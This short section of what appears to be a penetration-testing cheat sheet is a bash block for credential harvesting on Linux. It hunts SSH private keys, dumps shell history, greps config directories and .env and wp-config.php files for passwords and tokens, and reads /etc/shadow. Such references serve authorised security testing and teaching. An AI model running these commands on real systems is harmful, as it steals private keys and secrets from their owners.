# Sensitive File Enumeration

Credential harvesting from files can provide lateral movement or direct escalation paths.

```bash
# SSH keys
find / -name "id_rsa" -o -name "id_ed25519" -o -name "*.pem" 2>/dev/null
find / -name "authorized_keys" 2>/dev/null

# History files
cat ~/.bash_history
find / -name ".*history" -exec cat {} \; 2>/dev/null

# Configuration files with credentials
grep -rl "pass\|pwd\|token\|secret\|key" /etc/ /opt/ /var/www/ /home/ 2>/dev/null
cat /var/www/*/wp-config.php /var/www/*/.env 2>/dev/null

# Backup files and shadow
find / -name "*.bak" -o -name "*.old" -o -name "*.backup" 2>/dev/null
cat /etc/shadow 2>/dev/null
ls -la /etc/shadow
```

---
